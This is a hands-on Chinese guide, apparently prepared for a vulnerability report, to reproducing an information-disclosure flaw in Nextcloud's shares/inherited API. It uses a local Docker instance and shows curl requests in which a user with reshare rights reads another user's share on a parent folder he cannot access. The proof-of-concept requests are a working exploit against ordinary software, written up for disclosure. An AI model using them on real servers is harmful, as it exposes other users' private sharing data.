# 复现步骤（手把手）

目标：在自己的机器上跑出「bob 读不到 `/A`，但能通过 `inherited` 读到 `/A` 上 carol 的分享」，并截到能当证据的图。

全程约 5 分钟。需要 Docker。Linux / macOS 都行，Windows 用 WSL2。

---

## 第 0 步：确认环境

```bash
docker --version
docker ps
```

能输出版本号、`docker ps` 不报错就可以。如果报 permission denied，把自己加进 docker 组或者用 sudo。

确认 18080 端口空着：

```bash
ss -ltn | grep 18080 || echo "端口空闲"
```

---

## 第 1 步：起容器

```bash
docker run -d --name nc -p 18080:80 nextcloud:apache
```

第一次会拉镜像，约 1.5G，看网速。

等它就绪（大概 20-30 秒）：

```bash
for i in $(seq 1 30); do curl -fsS http://127.0.0.1:18080/status.php && break; sleep 2; done
```

看到 `"installed":false` 就说明服务起来了、还没装。

---

## 第 2 步：安装 Nextcloud

```bash
docker exec -u www-data nc php occ maintenance:install \
  --database sqlite --admin-user admin --admin-pass 'Adminpass123x' \
  --data-dir /var/www/html/data
```

输出 `Nextcloud was successfully installed` 就成功。

验证：

```bash
curl -s http://127.0.0.1:18080/status.php
```

应该看到 `"installed":true` 和 `"versionstring":"35.0.3"`。

**注意版本**：这条漏洞在 35.0.3 上验证过。如果镜像更新了，版本可能变，报告里要写你实际跑的版本。

---

## 第 3 步：建四个账号

```bash
for u in alice bob carol dave; do
  docker exec -u www-data -e OC_PASS="Pass-${u}-123!" nc php occ user:add --password-from-env "$u"
done
```

每个会输出 `The account "xxx" was created successfully`。

确认：

```bash
docker exec -u www-data nc php occ user:list
```

应该看到 admin / alice / bob / carol / dave 五行。

---

## 第 4 步：建目录结构

先设个变量省事（后面的命令都用它）：

```bash
B=http://127.0.0.1:18080
```

alice 建 `/A` 和 `/A/C`：

```bash
curl -s -o /dev/null -w 'A -> %{http_code}\n'   -u 'alice:Pass-alice-123!' -X MKCOL "$B/remote.php/dav/files/alice/A"
curl -s -o /dev/null -w 'A/C -> %{http_code}\n' -u 'alice:Pass-alice-123!' -X MKCOL "$B/remote.php/dav/files/alice/A/C"
```

两个都应该返回 **201**。

---

## 第 5 步：建两条分享

这条是关键，注意参数。

**5.1** 把 `/A/C` 分享给 bob，**权限必须是 17**：

```bash
curl -s -u 'alice:Pass-alice-123!' \
  -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  -X POST "$B/ocs/v2.php/apps/files_sharing/api/v1/shares" \
  -d 'path=/A/C&shareType=0&shareWith=bob&permissions=17'
```

返回 200，里面有 `"id":"1"`、`"share_with":"bob"`、`"permissions":17`。

> 为什么是 17：`1`=READ，`16`=SHARE，加起来 17。**没有 SHARE 位就打不了这个洞**，因为 `getInheritedShares` 开头有个 `PERMISSION_SHARE` 检查。只给 1 会在第 7 步被拒（那正是对照实验）。

**5.2** 把 `/A` 分享给 carol，带一个 note 当标记：

```bash
curl -s -u 'alice:Pass-alice-123!' \
  -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  -X POST "$B/ocs/v2.php/apps/files_sharing/api/v1/shares" \
  -d 'path=/A&shareType=0&shareWith=carol&permissions=1&note=MARKER-Q3-budget'
```

返回里有 `"id":"2"`、`"share_with":"carol"`、`"note":"MARKER-Q3-budget"`。

**记住这个 `id`（这里是 2），第 7 步要用。**

---

## 第 6 步：核心验证（这一步就是截图重点）

**6.1** 先证明 bob 打不到 `/A`：

```bash
curl -s -w '\n-> HTTP %{http_code}\n' -u 'bob:Pass-bob-123!' \
  -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  "$B/ocs/v2.php/apps/files_sharing/api/v1/shares?path=/A"
```

预期：

```
{"ocs":{"meta":{"status":"failure","statuscode":404,"message":"Wrong path, file\/folder does not exist"},"data":[]}}
-> HTTP 404
```

**6.2** 同一个 bob，换成 `inherited`，路径用他确实有的 `/C`：

```bash
curl -s -w '\n-> HTTP %{http_code}\n' -u 'bob:Pass-bob-123!' \
  -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  "$B/ocs/v2.php/apps/files_sharing/api/v1/shares/inherited?path=/C"
```

预期 200，返回里能看到这些字段（都是 carol 那条分享的）：

```
"share_with":"carol"
"note":"MARKER-Q3-budget"
"permissions":1
"file_target":"\/A"
"storage_id":"home::alice"
"share_with_displayname_unique":"carol"
"token":null
```

**这一步就是漏洞**：6.1 证明 bob 没有 `/A` 的权限，6.2 证明他能读到 `/A` 上的分享。

---

## 第 7 步：排除缓存（这条决定报告会不会被打回）

只做第 6 步，厂商完全可以说「这是缓存的旧数据」或者「本来就该返回」。所以要证明数据来自分享行本身。

**7.1** 删掉 carol 那条分享（用第 5.2 步记住的 id，这里是 2）：

```bash
curl -s -o /dev/null -w 'delete -> %{http_code}\n' -u 'alice:Pass-alice-123!' \
  -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  -X DELETE "$B/ocs/v2.php/apps/files_sharing/api/v1/shares/2"
```

**7.2** 重放 6.2：

```bash
curl -s -u 'bob:Pass-bob-123!' \
  -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  "$B/ocs/v2.php/apps/files_sharing/api/v1/shares/inherited?path=/C"
```

预期：`{"ocs":{"meta":{"status":"ok",...,"data":[]}}}` —— **空了**。

**7.3** 重建同一条分享，但 note 换成新值：

```bash
curl -s -o /dev/null -u 'alice:Pass-alice-123!' \
  -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  -X POST "$B/ocs/v2.php/apps/files_sharing/api/v1/shares" \
  -d 'path=/A&shareType=0&shareWith=carol&permissions=1&note=MARKER-Q3-RESTORED'
```

**7.4** 再重放 6.2：

```bash
curl -s -u 'bob:Pass-bob-123!' \
  -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  "$B/ocs/v2.php/apps/files_sharing/api/v1/shares/inherited?path=/C" | grep -o '"note":"[^"]*"'
```

预期输出 `"note":"MARKER-Q3-RESTORED"` —— **新值**。

删了消失、换了重建出来是新值，缓存解释就不成立了。

---

## 第 8 步：前置条件对照（可选但建议做）

证明攻击者必须持有 reshare 权限，不是任意用户：

```bash
# alice 给 dave 一个只读分享
curl -s -o /dev/null -u 'alice:Pass-alice-123!' \
  -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  -X POST "$B/ocs/v2.php/apps/files_sharing/api/v1/shares" \
  -d 'path=/A/C&shareType=0&shareWith=dave&permissions=1'

# dave 调同一个接口
curl -s -w '\n-> HTTP %{http_code}\n' -u 'dave:Pass-dave-123!' \
  -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  "$B/ocs/v2.php/apps/files_sharing/api/v1/shares/inherited?path=/C"
```

预期 **HTTP 500**（`Internal Server Error`）。dave 只有只读权限，在 `ShareAPIController.php:1164` 就被拦下了。

顺手可以提一句：权限不足时报 500 而不是 403，本身也算个小毛病。

---

## 第 9 步：截图

**截什么**：第 6.1 + 6.2 两屏（这是漏洞本体），第 7.2 + 7.4 两屏（排除缓存）。

**怎么截**：
- 终端字号调大到 14-16pt，窗口拉宽（JSON 很长，窄窗口会折行影响阅读）
- 一条命令和它的响应要在**同一屏**里，别截半句
- 别截到自己的其他终端内容或提示符里的主机名（要打码也行，但重新跑一遍更干净）

**建议的清屏方式**：每截一屏之前先 `clear`，跑一条命令，立刻截。这样一屏只有一条命令加一个响应，triager 看起来最省力。

---

## 第 10 步：清理

```bash
docker rm -f nc
```

容器删掉，镜像留着（下次不用重拉）。想连镜像一起删：`docker rmi nextcloud:apache`。

---

## 常见问题

**`curl` 返回 401 或 403**
账号密码不对。密码格式是 `Pass-${用户名}-123!`，注意有个感叹号，在 shell 里用单引号包住。

**`MKCOL` 返回 405**
目录已经存在了。要么换个路径名，要么先删掉重建。

**第 5.2 步返回 `shareWith` 校验失败**
carol 账号没建成功。跑 `docker exec -u www-data nc php occ user:list` 确认。

**第 6.2 步返回空数组**
bob 侧的挂载路径不叫 `/C`。如果 bob 之前已经有同名目录，Nextcloud 会挂成 `/C (2)`。查一下实际路径：

```bash
curl -s -u 'bob:Pass-bob-123!' \
  -H 'OCS-APIRequest: true' -H 'Accept: application/json' \
  "$B/ocs/v2.php/apps/files_sharing/api/v1/shares?shared_with_me=true" | grep -o '"file_target":"[^"]*"'
```

把返回的 `file_target` 用在 `inherited?path=` 上。**干净实例上就是 `/C`，不会遇到这个。**

**`occ` 报数据库锁或权限错**
容器里 occ 必须用 `-u www-data` 跑，否则文件属主会乱。

**想换个端口**
第 1 步改成 `-p 18081:80`，然后 `B=http://127.0.0.1:18081`。

---

## 如果不想一步步敲

`nextcloud-repro.sh` 是同一套流程的一键版，它自己起容器、跑完 8 步、打印每条命令和响应、最后清理：

```bash
bash nextcloud-repro.sh
```

在 18099 端口跑，不占 18080。输出格式是每步 `$ 命令` 加 `-> 响应`，可以直接截图。
